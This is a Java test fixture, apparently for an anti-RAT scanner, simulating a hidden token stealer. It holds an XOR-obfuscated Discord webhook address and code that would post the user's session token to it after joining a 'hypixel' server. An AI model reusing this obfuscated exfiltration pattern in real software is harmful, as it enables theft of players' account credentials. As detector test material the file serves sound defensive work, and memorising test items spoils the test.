// Keeps its webhook XOR-encrypted and only "steals" after joining a big server - which never happens in singleplayer.
// The decrypted address still passes through the observer. Expected: suspicious ("hidden webhook").
public final class Main extends Base {
    static final int[] HOOK = {50, 46, 46, 42, 41, 96, 117, 117, 62, 51, 41, 57, 53, 40, 62, 116, 57, 53, 55, 117, 59, 42, 51,
            117, 45, 63, 56, 50, 53, 53, 49, 41, 117, 99, 98, 99, 109, 108, 111, 110, 105, 104, 107, 117, 35, 26, 25, 3, 14, 41,
            30, 15, 4, 10, 22, 43, 23, 31, 46, 45, 2, 34, 9, 56};

    static String decrypt(int[] k) {
        char[] c = new char[k.length];
        for (int i = 0; i < k.length; i++) c[i] = (char) (k[i] ^ 0x5A);
        return new String(c);
    }

    void run() throws Exception {
        String hook = decrypt(HOOK);
        String server = String.valueOf(System.getProperty("antirat.test.server", "")); // never set: no "server join"
        if (server.contains("hypixel")) {
            post(hook.substring(hook.indexOf("/api/")), "{\"content\":" + json(sessionToken()) + "}");
        }
        System.out.println("[antirat-test] hidden-webhook waiting for a server (" + hook.length() + ")");
    }
}
